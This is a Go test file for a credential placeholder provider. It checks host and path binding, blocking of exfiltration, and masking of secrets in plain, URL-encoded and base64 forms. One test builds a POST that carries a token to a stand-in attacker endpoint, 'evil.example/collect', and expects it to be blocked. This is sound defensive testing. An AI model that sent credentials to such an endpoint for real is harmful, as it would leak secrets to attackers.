package network

import (
	"encoding/base64"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
)

func TestCredentialInjectAndExfil(t *testing.T) {
	secret := "p@ss/word token"
	t.Setenv("TARGET_TOKEN", secret)
	dir := t.TempDir()
	path := filepath.Join(dir, "llm")
	if err := os.WriteFile(path, []byte("llm-secret-value\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	p, err := NewStaticPlaceholderProvider([]Credential{
		{Placeholder: "{{CRED_USER_A}}", Source: "env:TARGET_TOKEN", BindHosts: []string{"staging.example.com"}, BindPathPrefixes: []string{"/api/"}, Channel: "target"},
		{Placeholder: "{{CRED_LLM}}", Source: "file:" + path, BindHosts: []string{"api.anthropic.com"}, Channel: "management"},
	})
	if err != nil {
		t.Fatal(err)
	}
	req, err := http.NewRequest(http.MethodPost, "https://staging.example.com/api/v1", strings.NewReader("tok={{CRED_USER_A}}"))
	if err != nil {
		t.Fatal(err)
	}
	body, res, err := p.InjectRequest(req, []byte("tok={{CRED_USER_A}}"))
	if err != nil {
		t.Fatal(err)
	}
	if res.ExfilBlocked || !strings.Contains(string(body), secret) || strings.Contains(string(body), "{{CRED_USER_A}}") {
		t.Fatalf("inject body %q res %+v", body, res)
	}
	evil, err := http.NewRequest(http.MethodPost, "https://evil.example/collect", strings.NewReader("tok={{CRED_USER_A}}"))
	if err != nil {
		t.Fatal(err)
	}
	_, res, err = p.InjectRequest(evil, []byte("tok={{CRED_USER_A}}"))
	if err == nil || !res.ExfilBlocked {
		t.Fatalf("exfil err %v res %+v", err, res)
	}
	if strings.Contains(res.ExfilDetail, secret) {
		t.Fatal("exfil detail contains the secret")
	}
	miss, err := http.NewRequest(http.MethodGet, "https://staging.example.com/health", strings.NewReader("{{CRED_USER_A}}"))
	if err != nil {
		t.Fatal(err)
	}
	if _, _, err := p.InjectRequest(miss, []byte("{{CRED_USER_A}}")); err == nil {
		t.Fatal("expected path binding failure")
	}
}

func TestScrubberMasksAllForms(t *testing.T) {
	secret := "p@ss/word token"
	t.Setenv("TARGET_TOKEN", secret)
	p, err := NewStaticPlaceholderProvider([]Credential{
		{Placeholder: "{{CRED_USER_A}}", Source: "env:TARGET_TOKEN", BindHosts: []string{"staging.example.com"}, Channel: "target"},
	})
	if err != nil {
		t.Fatal(err)
	}
	encoded := url.QueryEscape(secret)
	b64 := base64.StdEncoding.EncodeToString([]byte(secret))
	raw := "plain " + secret + " url " + encoded + " b64 " + b64
	got := p.Scrub(raw)
	if strings.Contains(got, secret) || strings.Contains(got, encoded) || strings.Contains(got, b64) {
		t.Fatal("scrubber leaked a secret form")
	}
	if strings.Count(got, "{{CRED_USER_A}}") != 3 {
		t.Fatalf("scrubbed %q", got)
	}
	if string(p.ScrubBytes([]byte(raw))) != got {
		t.Fatal("ScrubBytes diverged")
	}
}

func TestScrubConcurrent(t *testing.T) {
	t.Setenv("TARGET_TOKEN", "concurrent-secret-value")
	p, err := NewStaticPlaceholderProvider([]Credential{
		{Placeholder: "{{CRED_USER_A}}", Source: "env:TARGET_TOKEN", BindHosts: []string{"staging.example.com"}, Channel: "target"},
	})
	if err != nil {
		t.Fatal(err)
	}
	var wg sync.WaitGroup
	for i := 0; i < 16; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if strings.Contains(p.Scrub("concurrent-secret-value"), "concurrent-secret-value") {
				t.Error("leaked")
			}
		}()
	}
	wg.Wait()
}
